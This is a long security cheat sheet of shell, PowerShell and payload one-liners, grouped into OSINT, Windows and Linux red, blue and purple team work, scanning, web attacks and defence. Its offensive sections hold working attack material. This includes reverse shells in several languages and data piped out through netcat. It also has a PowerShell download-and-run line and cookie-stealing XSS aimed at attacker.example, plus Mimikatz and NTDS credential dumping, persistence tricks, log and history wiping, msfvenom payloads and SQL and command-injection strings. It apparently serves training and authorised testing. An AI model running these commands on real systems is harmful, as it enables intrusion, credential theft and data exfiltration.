# Command list

More than 400 commands in short groups, with a note on what each group is for. The [page](https://siteq8.github.io/ctf-notes/) holds a shorter list with search. Names such as `example.com`, `TARGET` and `DOMAIN` are for you to replace.

- [OSINT](#osint)
- [Windows, red team](#windows-red-team)
- [Windows, blue team](#windows-blue-team)
- [Windows, purple team](#windows-purple-team)
- [Linux, red team](#linux-red-team)
- [Linux, blue team](#linux-blue-team)
- [Linux, purple team](#linux-purple-team)
- [Network](#network)
- [Web applications](#web-applications)
- [Exploitation](#exploitation)
- [Defence](#defence)

## OSINT

### Domains and DNS

**WHOIS**
```bash
whois example.com
whois -h whois.arin.net 192.168.1.1
```
Who registered a name, when, through which registrar, and its name servers. The contact details are usually hidden now.

**DNS with nslookup**
```bash
nslookup example.com
nslookup -type=MX example.com
nslookup -type=NS example.com
nslookup example.com 8.8.8.8
```
The address of a name, or its mail and name servers, from your own DNS server or from one you choose.

**DNS with dig**
```bash
dig example.com
dig example.com +short
dig example.com @8.8.8.8
dig example.com +noall +answer
dig example.com +trace
dig example.com +stats
```
Ask a DNS server directly, follow the answer down from the root servers, or show how long the query took.

**Name of an address**
```bash
dig -x 192.168.1.100
nslookup 192.168.1.100
host 192.168.1.100
```
The PTR record of an address, which often says whose machine it is or what it does.

**Zone transfer**
```bash
dig @ns1.example.com example.com AXFR
dig @ns.example.com example.com AXFR
nslookup -type=AXFR example.com ns1.example.com
```
Asks a name server for its whole zone. Most refuse, and one that does not has given away the full list of names.

**Subdomains**
```bash
dig *.example.com +short
for sub in www mail ftp admin test dev staging; do dig $sub.example.com +short; done
```
Tries common names one by one. The first line shows whether the domain answers for any name at all.

### Search engines

**Documents on a site**
```bash
site:example.com filetype:pdf
site:example.com filetype:doc
site:example.com filetype:xls
site:example.com filetype:xlsx
site:example.com filetype:ppt
```
Files that Google has read on a site: reports, slides and spreadsheets, some of them never meant to be public.

**Admin and login pages**
```bash
site:example.com inurl:admin
site:example.com inurl:login
site:example.com inurl:panel
site:example.com inurl:dashboard
site:example.com inurl:wp-admin
site:example.com inurl:administrator
```
Pages of a site whose address holds a word such as admin or login.

**Backups and configuration files**
```bash
site:example.com inurl:backup
site:example.com inurl:config
site:example.com inurl:database
site:example.com inurl:cache
site:example.com filetype:sql
site:example.com filetype:bak
```
Backups, settings and database exports that were left within reach of the web server.

**Passwords and keys on a site**
```bash
site:example.com password:
site:example.com api_key:
site:example.com secret:
site:example.com token:
site:example.com username:
```
Words that stand beside a password or a key in a page that Google has kept.

**Passwords and keys on GitHub**
```bash
site:github.com example.com password
site:github.com example.com api_key
site:github.com "company name" secret
site:github.com organization credentials
```
The same words in public code. A key found this way has to be replaced, because deleting the file leaves it in the history.

### People and companies

**Employees on LinkedIn**
```bash
site:linkedin.com "Example Corporation"
site:linkedin.com example.com
site:linkedin.com "company" location:"City, Country"
```
Names and job titles of the people who work at a company.

**Social networks**
```bash
site:twitter.com "Example Corp" employee
site:facebook.com example.com
site:instagram.com example.com
```
Accounts of a company and of the people who say they work there.

**Email addresses**
```bash
site:example.com @example.com
site:example.com email:
site:example.com contact:
```
Find the addresses a company publishes and the pattern they follow.

**Company records**
```bash
site:linkedin.com example.com OR "Example Corporation"
site:crunchbase.com "Example Corporation"
site:bloomberg.com "Example Corporation"
```
What public directories say about a company, its owners and its investors.

### Certificates

**Certificate of a server**
```bash
openssl s_client -connect example.com:443 -showcerts
openssl s_client -connect example.com:443 -showcerts < /dev/null
```
The names a certificate covers, who issued it and when it ends. The list of names can hold subdomains you did not know.

**Certificate logs**
```bash
curl 'https://crt.sh/?q=%.example.com&output=json'
curl 'https://crt.sh/?q=example.com&output=json'
```
Every certificate issued for a domain, from the public transparency logs.

**Subdomains in certificates**
```bash
curl 'https://censys.io/api/v1/search/certificates' -d '{"query":"example.com"}'
```
The same search in Censys, which needs an account.

### Archives

**Wayback Machine**
```bash
curl 'https://archive.org/wayback/available?url=example.com&output=json'
curl 'https://web.archive.org/web/20200101000000*/example.com'
```
Earlier versions of a site, with pages and technology it no longer uses.

**Internet Archive**
```bash
curl -s 'https://archive.org/advancedsearch.php?q=domain:example.com&fl=identifier&output=json'
```
What the archive holds for a domain, as JSON.

### Addresses and networks

**About an address**
```bash
whois 8.8.8.8
curl 'https://ipinfo.io/8.8.8.8'
curl 'https://api.abuseipdb.com/api/v2/check?ipAddress=8.8.8.8'
```
The network an address belongs to, where it is thought to be, and the reports of abuse against it.

**About a network (ASN)**
```bash
whois -h whois.radb.net AS12345
curl 'https://api.bgpview.io/asn/12345'
```
Who runs a network and which address ranges it announces.

## Windows, red team

### The system

**Windows version**
```bash
ver
wmic os get caption,version,buildnumber
systeminfo | findstr /B /C:"OS"
```
The version and build, which say what the host is missing.

**System information**
```bash
systeminfo
systeminfo /s TARGET /u DOMAIN\USER /p PASSWORD
wmic computersystem get Name,Domain,Manufacturer
```
Hardware, system version, updates and network configuration of the host.

**Installed updates**
```bash
wmic qfe list
wmic qfe list brief /format:csv
Get-HotFix -ComputerName TARGET
```
The updates that are in place. What is not in the list may still be open.

**Running processes**
```bash
tasklist /v
tasklist /v /s TARGET
Get-Process | Select-Object Name,Id,WorkingSet
wmic process list full
```
What is running, and under which account.

**Users and groups**
```bash
whoami
whoami /all
whoami /user /groups /priv /fo list
net user
net user /domain
```
The current user, their groups and privileges, then the users of the host and of the domain.

**Administrators**
```bash
net localgroup Administrators
net group "Domain Admins" /domain
net group "Enterprise Admins" /domain
```
Members of the local and domain groups that control everything.

### Active Directory

**The domain**
```bash
nltest /domain_trusts
nltest /dclist:DOMAIN
net group "Domain Controllers" /domain
```
The domain controllers, and the other domains this one trusts.

**Users and groups of the domain**
```bash
net user /domain
net group /domain
net group "Domain Users" /domain
net localgroup "Remote Desktop Users"
```
The users and groups of the domain, and who may use Remote Desktop.

**Computers of the domain**
```bash
net view
net view /domain
Get-ADComputer -Filter *
```
The other computers this one can see.

### Network settings

**Network adapters**
```bash
ipconfig
ipconfig /all
ipconfig /all | findstr /C:"IPv4" /C:"DNS"
```
Adapters, addresses and DNS servers.

**Connections**
```bash
netstat -ano
netstat -ano -p tcp
netstat -ano -p udp
Get-NetTCPConnection -State Established
```
Each connection with the number of the process that opened it.

**Listening ports**
```bash
netstat -an | findstr LISTENING
netstat -ano -p tcp | findstr LISTENING
ss -tulpn
```
The ports that wait for a connection. `ss` is the Linux command.

**Routes**
```bash
route print
route print -4
route print -6
Get-NetRoute
```
Where the host sends its traffic, which shows the other networks it can reach.

**Neighbours (ARP)**
```bash
arp -a
arp -a -N 192.168.1.100
Get-NetNeighbor
```
The machines this one has spoken to on the local network.

**Names looked up lately**
```bash
ipconfig /displaydns
Get-DnsClientCache
```
The DNS cache, which shows the sites the host has reached.

### Registry and installed software

**Reading the registry**
```bash
reg query HKLM\Software
reg query HKCU\Software
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion"
```
Installed software and system settings, as the registry keeps them.

**Saved passwords**
```bash
reg query "HKCU\Software\Microsoft\Windows NT\CurrentVersion\PasswordVault"
cmdkey /list
vault.exe list
```
Accounts that Windows has been asked to remember.

**Installed programs**
```bash
wmic product list
wmic product list brief
Get-WmiObject -Class Win32_Product
```
What was installed, and in which version.

### Where privileges are weak

**Privileges of the user**
```bash
whoami /priv
whoami /priv /fo list
Get-Process -Name powershell -IncludeUserName
```
The rights the current user holds. SeImpersonate and SeDebug matter most.

**Is UAC on**
```bash
REG QUERY HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
Get-ItemProperty Registry::HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System
```
Whether Windows asks before a program runs as administrator.

**Permissions of a file**
```bash
icacls C:\Windows\System32\drivers\etc\hosts
icacls "C:\Program Files"
Get-Acl "C:\Users"
```
Who may change a file or a folder that should be closed.

**Service paths**
```bash
wmic service get name,pathname | findstr /v "C:\Windows"
Get-WmiObject win32_service | Where-Object {$_.pathname -notmatch 'System32'} | Select pathname
```
Services outside the Windows folder. A path with a space and no quotes can start the wrong program.

**Missing DLL files**
```bash
where /q wlbsctrl
Dependency Walker (depends.exe)
Process Monitor
```
Libraries that a program looks for and does not find. The last two are tools with a window.

### Persistence

**Run key**
```bash
reg ADD HKCU\Software\Microsoft\Windows\CurrentVersion\Run /V TaskName /t REG_SZ /D C:\payload.exe /f
reg ADD HKLM\Software\Microsoft\Windows\CurrentVersion\Run /V Service /t REG_SZ /D C:\payload.exe /f
```
A program that starts each time the user, or anyone, logs on. It is the first place a defender looks.

**Scheduled task**
```bash
schtasks /Create /F /SC MINUTE /MO 5 /TN Maintenance /TR "cmd /c whoami > C:\temp\output.txt"
schtasks /Create /F /SC DAILY /ST 09:00 /TN BackupTask /TR C:\payload.exe
schtasks /Create /F /SC ONLOGON /TN UserTask /TR powershell.exe /RU SYSTEM
```
A program that runs every few minutes, every day or at logon. The creation is event 4698.

**Service**
```bash
sc create ServiceName binpath= "C:\payload.exe" start= auto depend= tcpip
sc start ServiceName
sc query ServiceName
```
A program that starts with Windows, before anyone logs on. The creation is event 7045.

**Startup folder**
```bash
copy payload.exe "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\"
copy payload.vbs "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\"
```
A file in this folder opens when the user logs on.

**WMI subscription**
```bash
wmic /NAMESPACE:"\\root\subscription" PATH __EventFilter CREATE Name="Persistence",EventNamespace="root\cimv2",QueryLanguage="WQL",Query="SELECT * FROM __InstanceModificationEvent WHERE TargetInstance ISA 'Win32_PerfFormattedData' AND TargetInstance.Name='PerfOS'"
```
A filter that waits for a change in the system. A consumer has to be bound to it before it does anything.

### Gaining privileges

**Tokens of other users, in Meterpreter**
```bash
use incognito
list_tokens -u
impersonate_token DOMAIN\\USER
steal_token PID
```
Takes the identity of a user who is logged on to the same host.

**Become SYSTEM, in Meterpreter**
```bash
getsystem
getsystem -t 1
getsystem -t 2
getsystem -t 3
```
Tries one technique after another, or the one you number.

**Around UAC**
```bash
fodhelper.exe
eventvwr.exe
computerdefaults.exe
sdclt.exe
```
Windows programs that run as administrator without asking. UAC set to always notify stops most of them.

**Code in another process**
```bash
inject PID C:\path\to\payload.dll
reflective_inject PID C:\path\to\payload.dll
```
Loads a library into a process that is already running.

**Move to another process, in Meterpreter**
```bash
migrate PID
migrate -N explorer.exe
```
Moves the session into a process that will stay open.

### Stored passwords and hashes

**Credential Manager**
```bash
cmdkey /list
vaultcmd /list
dpapi.exe /in:"C:\path\to\credential"
```
The entries Windows keeps for the user.

**Passwords in memory, in Mimikatz**
```bash
sekurlsa::logonpasswords
sekurlsa::msv
sekurlsa::kerberos
sekurlsa::tspkg
```
Reads the passwords and hashes of the users who are logged on. Credential Guard is there to stop it.

**SAM and SYSTEM hives**
```bash
reg save HKLM\sam C:\sam.bak
reg save HKLM\system C:\system.bak
```
The two files that hold the hashes of the local accounts.

**Database of the domain (NTDS.dit)**
```bash
ntdsutil "ifm" "create full C:\temp" quit quit
vssadmin list shadows
copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds\ntds.dit" C:\ntds.dit
```
A copy of the file that holds the hash of every account in the domain. It can only be taken on a domain controller.

### Moving to other machines

**WinRM**
```bash
winrs -r:TARGET -u:DOMAIN\USER -p:PASSWORD cmd /c whoami
winrs -r:TARGET -u:DOMAIN\USER -p:PASSWORD powershell "Get-Process"
```
Runs a command on another machine through Windows Remote Management.

**PsExec**
```bash
psexec \\TARGET -u DOMAIN\USER -p PASSWORD cmd
psexec \\TARGET -s cmd
```
Runs a command on another machine over SMB. It leaves a service behind it in the log, event 7045.

**Pass the hash**
```bash
sekurlsa::pth /user:Administrator /domain:DOMAIN /ntlm:HASH /run:cmd
invoke-wmimethod -path win32_process -name create -argumentlist "cmd /c whoami > C:\temp\output.txt" -computername TARGET -credential $cred
```
Uses the hash of a password in its place, where NTLM is still accepted.

**Kerberoasting**
```bash
GetUserSPNs.ps1 -Domain DOMAIN -SamAccountName USER
Invoke-Kerberoast
```
Asks for the tickets of service accounts. Those with a weak password can then be cracked away from the network.

## Windows, blue team

### Watching the system

**Event logs**
```bash
Get-EventLog -LogName System -Newest 100
Get-EventLog -LogName Security -InstanceId 4688
wevtutil qe Security /c:10
```
The latest system events, new processes (4688) and security events.

**Processes**
```bash
Get-Process | Where-Object {$_.ProcessName -like "*pwsh*"}
Tasklist /v /fo list | find /i "powershell"
wmic process list brief where name="cmd.exe"
```
Shells that are open and the commands that started them.

**Connections**
```bash
Get-NetTCPConnection -State Established
netstat -ano | findstr ESTABLISHED
```
Which process is talking to which address.

**Programs that start at logon**
```bash
Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Run
```
The two Run keys, for the user and for the machine.

### Security settings

**Windows Firewall**
```bash
netsh advfirewall show allprofiles
netsh advfirewall firewall add rule name="Block Port" dir=out action=block localport=4444 protocol=tcp
```
The state of each profile, and a rule that stops one port.

**User Account Control**
```bash
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System
powershell "Get-ItemProperty REGISTRY::HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System"
```
Whether UAC is on, and how strict it is.

**Password policy**
```bash
net accounts
net accounts /domain
gpresult /h report.html
```
Length, age and lockout of passwords, and a report of the policies that reached this computer.

**Audit policy**
```bash
auditpol /get /category:*
auditpol /set /category:Object_Access /success:enable /failure:enable
```
Choose which events Windows records.

### Signs of an attack

**New accounts and logons**
```bash
Get-EventLog -LogName Security -InstanceId 4720,4722,4624
```
Accounts created (4720) or enabled (4722), beside successful logons (4624).

**Privileges in new processes**
```bash
Get-EventLog -LogName Security -InstanceId 4688 | Where-Object {$_.Message -like "*SeDebugPrivilege*"}
```
New processes (4688) whose event names the privilege that lets one program read another.

**Persistence**
```bash
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Run
Get-ScheduledTask | Where-Object {$_.Principal.UserId -eq "SYSTEM"}
```
Programs that start at logon, and scheduled tasks that run as SYSTEM.

**Data that leaves**
```bash
Get-NetTCPConnection -State Established | Where-Object {$_.RemotePort -notin 443,80,53}
```
Open connections to ports other than web and DNS.

## Windows, purple team

### Testing the detection

**Logons on many machines**
```bash
crackmapexec smb 192.168.1.0/24 -u user -p password
impacket-wmiexec -codec utf-8 DOMAIN/USER:PASSWORD@TARGET
```
One account tried across a network. The logs should show it as 4624 or 4625 on every machine.

**A download in PowerShell**
```bash
cmd /c powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.example/ps.ps1')"
```
A common first step of an attack. Script block logging (4104) should record it.

**A new administrator**
```bash
net user TestAttacker /add
net localgroup Administrators TestAttacker /add
schtasks /create /tn TestTask /tr "cmd /c whoami" /sc onlogon
```
An account, its place among the administrators and a task: events 4720, 4732 and 4698. Delete all three when you finish.

## Linux, red team

### The system

**Kernel and distribution**
```bash
uname -a
cat /etc/os-release
cat /etc/issue
uname -r | cut -d. -f1-2
```
The kernel and the distribution, which say what the host is missing.

**System information**
```bash
cat /proc/version
hostnamectl
dmidecode
```
Distribution, kernel and hardware of the host.

**Processor and memory**
```bash
lscpu
cat /proc/cpuinfo | grep processor | wc -l
free -h
cat /proc/meminfo
```
CPU architecture and memory configuration.

**Users**
```bash
whoami
id
cat /etc/passwd
awk -F: '{print $1}' /etc/passwd | sort
```
The accounts of the host. Most of those with a number under 1000 belong to services.

**Groups**
```bash
groups
cat /etc/group
getent group
```
The groups of the user and of the host. Members of `docker` or `disk` can become root.

**What sudo allows**
```bash
sudo -l
sudo -l -U $USER
sudo -l 2>&1 | grep NOPASSWD
```
The commands the user may run as root, and those that ask for no password.

### Gaining privileges

**Kernel**
```bash
uname -r
searchsploit kernel $(uname -r)
/tmp/kernel_exploit
```
The kernel version, and the public exploits written for it. Some of them stop the machine.

**SUID files and capabilities**
```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -4000 -type f -exec ls -la {} \;
getcap -r / 2>/dev/null
```
Programs that run with the rights of their owner, whoever starts them.

**A loose sudo rule**
```bash
sudo -l | grep NOPASSWD
sudo /usr/bin/python -c 'import pty; pty.spawn("/bin/bash")'
sudo /bin/bash
```
A program that sudo allows and that can open a shell.

**Cron jobs**
```bash
crontab -l
for user in $(cut -f1 -d: /etc/passwd); do crontab -u $user -l 2>/dev/null; done
cat /etc/cron.d/*
```
What runs on a schedule. A script that others can write to runs as its owner.

**Files anyone can write to**
```bash
find / -perm -002 -type f 2>/dev/null
find / -writable -type f 2>/dev/null
```
Files whose permissions let any user change them.

### Persistence

**SSH key**
```bash
mkdir -p ~/.ssh
echo "attacker_public_key" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```
A key added to an account opens it without a password. Watch `authorized_keys` for changes.

**Cron job**
```bash
crontab -e
(crontab -l 2>/dev/null; echo "*/5 * * * * /usr/bin/python /tmp/backdoor.py") | crontab -
```
A command that runs again every few minutes.

**Web shell**
```bash
cp /tmp/shell.php /var/www/html/
php -r '$sock=fsockopen("IP",PORT);exec("/bin/bash -i <&3 >&3 2>&3");'
```
A page on the web server that takes commands.

**Service**
```bash
systemctl edit service-name
/etc/init.d/service-name modify
```
A change to a service that starts with the system.

### After access

**Reverse shell in Bash**
```bash
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1
/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'
```
The host connects back and hands over a shell.

**Reverse shell in Python**
```bash
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("192.168.1.100",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.Popen(["/bin/sh","-i"]);p.wait()'
```
The same in Python 2 and in Python 3.

**Reverse shell with Netcat**
```bash
nc -e /bin/bash 192.168.1.100 4444
nc -l -p 4444 -e /bin/bash
```
The same with Netcat. Many versions are built without `-e`.

**Reverse shell in Perl**
```bash
perl -e 'use Socket;$i="192.168.1.100";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">\\&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```
The same in Perl.

**Files over the network**
```bash
tar czf - /important/data | nc 192.168.1.100 4444
tar czf - /home/user | openssl enc -aes-256-cbc -salt | nc 192.168.1.100 4444
find / -type f -size -5M 2>/dev/null | tar czf - -T - | nc 192.168.1.100 4444
```
A folder packed and sent through Netcat, plain or encrypted.

**Password hashes**
```bash
cat /etc/shadow
hashcat -m 1800 /etc/shadow wordlist.txt
john --wordlist=rockyou.txt /etc/shadow
```
The hashes of the local accounts, and two tools that test them against a word list.

**Command history**
```bash
cat /dev/null > ~/.bash_history
cat /dev/null > ~/.zsh_history
history -c
unset HISTFILE
export HISTFILE=/dev/null
```
Empties the history of the shell. A log kept on another server is not touched.

## Linux, blue team

### Watching the system

**Processes**
```bash
ps auxww
top -b -n 1 | head -50
ps auxww | grep -E "(bash|sh|nc|perl|python)"
```
Everything that is running, then the shells and interpreters among them.

**Ports and connections**
```bash
netstat -tulpn
ss -tulpn
lsof -i -P -n
```
The programs that listen, and what they are connected to.

**Files that changed**
```bash
tripwire --check
aide --check
samhain -c /etc/samhainrc --check
```
Compares the system files with a record taken when they were clean.

**Logs**
```bash
tail -f /var/log/auth.log
tail -f /var/log/syslog
tail -f /var/log/secure
grep "Failed password" /var/log/auth.log
```
The login and system logs as they are written. Red Hat keeps logins in `secure`.

### Hardening

**Firewall with UFW**
```bash
ufw enable
ufw default deny incoming
ufw allow ssh
ufw allow 80/tcp
ufw allow 443/tcp
```
Closes everything that comes in except SSH and the web.

**Firewall with iptables**
```bash
iptables -A INPUT -p tcp --dport 22 -j ACCEPT
iptables -A INPUT -p tcp --dport 80 -j ACCEPT
iptables -A INPUT -p tcp --dport 443 -j ACCEPT
iptables -A INPUT -j DROP
```
The same with iptables. The last rule drops the rest, so add it last.

**SELinux and AppArmor**
```bash
semanage user -l
apparmor_status
aa-enforce /etc/apparmor.d/
```
The state of the two systems that confine a program to what it needs.

**Permissions of key files**
```bash
chmod 600 ~/.ssh/authorized_keys
chmod 700 ~/.ssh
chmod 644 /etc/passwd
chmod 000 /etc/shadow
```
Permissions for the SSH folder and for the files that hold the accounts.

### Signs of an attack

**Failed SSH logins**
```bash
grep "Failed password" /var/log/auth.log | grep sshd | wc -l
grep "Invalid user" /var/log/auth.log | tail -10
```
How many there were, and which names were tried.

**Use of sudo**
```bash
grep "sudo" /var/log/auth.log
auditctl -w /etc/sudoers -p wa -k sudoers_modifications
```
Who used sudo, and a rule that records any change to its settings.

**Viruses with ClamAV**
```bash
freshclam
clamscan -r /home/
clamscan -r /
```
Updates the signatures, then scans a folder or the whole disk.

**Traffic**
```bash
tcpdump -i eth0 -c 100
tshark -i eth0
suricata -c /etc/suricata/suricata.yaml -i eth0
```
A short capture, or the alerts of Suricata.

## Linux, purple team

### Threat hunting

**Processes that look wrong**
```bash
ps auxww | grep -E "(nc|bash|python|perl|ruby)"
lsof -p PID -n
strace -p PID
```
Shells and interpreters that are open, then the files and system calls of one process.

**Persistence**
```bash
find /etc/cron.* -type f
cat ~/.bashrc ~/.profile
find / -name ".ssh" -type d 2>/dev/null
```
Scheduled jobs, start-up files of the shell and folders of SSH keys.

**Data that leaves**
```bash
grep -r "nc\|curl\|wget" /home
find / -mtime -1 -size +100M 2>/dev/null
```
Transfer tools named in home folders, and large files made in the last day.

## Network

### Finding hosts

**Ping sweep**
```bash
for i in {1..254}; do ping -c 1 192.168.1.$i > /dev/null && echo "192.168.1.$i is up" & done
fping -a -g 192.168.1.0/24
```
Pings each address of the network in turn.

**Hosts with Nmap**
```bash
nmap -sn 192.168.1.0/24
nmap -sn --exclude 192.168.1.1 192.168.1.0/24
nmap -sn -iL targets.txt
```
Finds the hosts that are up and leaves their ports alone.

**Hosts with ARP**
```bash
arp-scan -l
arp-scan -I eth0 192.168.1.0/24
```
Finds the hosts of the local network, including those that do not answer a ping.

### Finding ports and services

**Everything about a host**
```bash
nmap -A -sV -p- -T4 192.168.1.100
nmap -A -sV -p- -T4 -O 192.168.1.100 -oX scan.xml
```
Ports, services and operating system in one scan.

**Services and versions**
```bash
nmap -sV 192.168.1.100
nmap -sV --version-intensity 9 192.168.1.100
```
The program behind each open port, and its version.

**Operating system**
```bash
nmap -O 192.168.1.100
nmap -O --osscan-guess 192.168.1.100
```
A guess at the system from the way it answers.

**UDP ports**
```bash
nmap -sU 192.168.1.100
nmap -sU -p 53,123,161 192.168.1.100
```
The UDP ports. It is slow, so name the ones you need.

**Nmap scripts**
```bash
nmap -sC 192.168.1.100
nmap --script=smb-os-discovery 192.168.1.100
nmap --script=http-robots.txt 192.168.1.100
```
The default scripts, or one by name.

### DNS and Netcat

**Zone transfer**
```bash
dig @ns1.example.com example.com AXFR
nslookup -type=axfr example.com ns1.example.com
```
Asks a name server for its whole zone.

**Name of an address**
```bash
dig -x 192.168.1.100
nslookup 192.168.1.100
host 192.168.1.100
```
Find hostnames from IP addresses.

**Ports with Netcat**
```bash
nc -zv -w 2 192.168.1.100 1-1000
for port in 22 80 443 3306 5432; do nc -zv -w 2 192.168.1.100 $port; done
```
Tries a range of ports, or a short list of them.

### Reading traffic

**Capture**
```bash
tcpdump -i eth0 -w capture.pcap
tcpdump -i eth0 -n host 192.168.1.100
tcpdump -i eth0 -n "tcp port 80 or tcp port 443"
```
Writes the traffic to a file, or shows that of one host or of the web.

**Wireshark**
```bash
wireshark -i eth0
wireshark -r capture.pcap
tshark -r capture.pcap -T fields -e ip.src -e tcp.dstport
```
Opens an interface or a file. TShark prints chosen fields from it.

## Web applications

### SQL injection

**A login form**
```sql
' OR '1'='1' -- -
' OR 1=1 -- -
admin' --
' OR '1'='1
```
A condition that is always true, put where the name goes.

**UNION**
```sql
' UNION SELECT version(),database(),user() -- -
' UNION SELECT @@version,@@datadir,user() -- -
' UNION SELECT NULL,table_name FROM information_schema.tables -- -
```
Adds a second question to the first, and its answer appears in the page.

**By delay**
```sql
' AND SLEEP(5) -- -
' AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- -
' OR SLEEP(5) -- -
```
The page says nothing, so a wait of five seconds is the answer.

**True or false**
```sql
' AND 1=1 -- -
' AND 1=2 -- -
' AND SUBSTRING(version(),1,1)='5' -- -
```
The page changes with the answer, one character at a time.

### Cross-site scripting (XSS)

**Reflected XSS**
```html
\"><script>alert('XSS')</script>
\"><img src=x onerror=alert('XSS')>
\"><svg onload=alert('XSS')>
```
A script in the address or in a form, which the page repeats.

**Stored XSS**
```html
<script>fetch('http://attacker.example/log?cookie='+document.cookie)</script>
<img src=x onerror="fetch('http://attacker.example/'+btoa(JSON.stringify(document.cookie)))">
```
A script that the site keeps and shows to everyone who opens the page.

**DOM XSS**
```javascript
<script>
var url = new URL(window.location);
var param = url.searchParams.get('search');
document.write(param);
</script>
```
A page that writes part of its own address without cleaning it.

### File uploads

**A file that runs**
```bash
shell.php
shell.php5
shell.phtml
shell.asp
shell.aspx
shell.jsp
```
Endings that a web server may run in place of showing.

**Around a filter**
```bash
shell.php.jpg
shell.jpg.php
shell.php%00.jpg
shell.php::$DATA
```
Names that a weak check of the ending lets through.

### Path traversal

**Path traversal**
```
../../../../etc/passwd
../../windows/win.ini
...\/...\/...\/windows/system32/drivers/etc/hosts
....//....//....//etc/passwd
```
A path that climbs out of the folder of the site.

### Command injection

**Command injection**
```bash
; whoami ;
| cat /etc/passwd
`id`
$(whoami)
```
A second command after the first, where a site passes text to the shell.

## Exploitation

### Metasploit

**Opening Metasploit**
```bash
msfconsole
msfconsole -r exploit.rc
```
Opens the console, or runs the commands of a file.

**Making a payload**
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf -o shell.elf
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -o shell.php
```
A program that connects back, for Windows, for Linux or for PHP.

**Running an exploit**
```
use exploit/windows/smb/ms17_010_eternalblue
set RHOST 192.168.1.100
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.100
exploit
```
Choose the module, set the target and your own address, then run it.

### Cracking hashes

**John the Ripper**
```bash
john hashes.txt
john --wordlist=rockyou.txt hashes.txt
john --rules hashes.txt
john --format=NT hashes.txt
```
Tests a word list against a file of hashes on the processor.

**Hashcat**
```bash
hashcat -m 1000 -a 0 hashes.txt rockyou.txt
hashcat -m 1800 -a 0 shadow.txt wordlist.txt
hashcat -m 5500 -a 0 ntds.dit wordlist.txt
```
Does the same on the graphics card. The number after `-m` is the kind of hash.

### Guessing passwords

**Hydra**
```bash
hydra -l admin -P rockyou.txt -f 192.168.1.100 http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
hydra -L users.txt -P passes.txt 192.168.1.100 ssh
hydra -l root -P wordlist.txt 192.168.1.100 ftp
```
Tries names and passwords against a login over the network. It is loud, and it locks accounts.

**A loop in Bash**
```bash
for pass in $(cat wordlist.txt); do ssh user@target -p $pass 2>/dev/null && echo "Found: $pass"; done
```
The same idea in one line of Bash.

## Defence

### Intrusion detection

**Snort**
```bash
snort -c /etc/snort/snort.conf -i eth0 -A full
snort -c /etc/snort/snort.conf -r capture.pcap
```
Compares traffic with rules, from an interface or from a file.

**Suricata**
```bash
suricata -c /etc/suricata/suricata.yaml -i eth0
suricata -r capture.pcap -c /etc/suricata/suricata.yaml
```
Watch the traffic with Suricata rules.

### Files and logs of a host

**Files that changed**
```bash
aide --init
aide --check
tripwire --init
tripwire --check
```
The first command of each tool makes the record, and the second compares with it.

**Logs**
```bash
grep "Failed" /var/log/auth.log
auditctl -l
tail -f /var/log/secure
```
Failed logins, the audit rules in force and the login log of Red Hat.

### Firewall and traffic

**Firewall rules**
```bash
ufw status
iptables -L -n
firewall-cmd --list-all
```
The rules in force, from three firewalls.

**Traffic**
```bash
tcpdump -i eth0 -w traffic.pcap
zeek -r capture.pcap
nfdump -R /flows/ -s ip/bytes -n 20
```
A capture to a file, the logs that Zeek writes from one, and the addresses that moved the most data.

## Before you use them

The commands are for learning, for competitions, and for systems you own or have written permission to test.
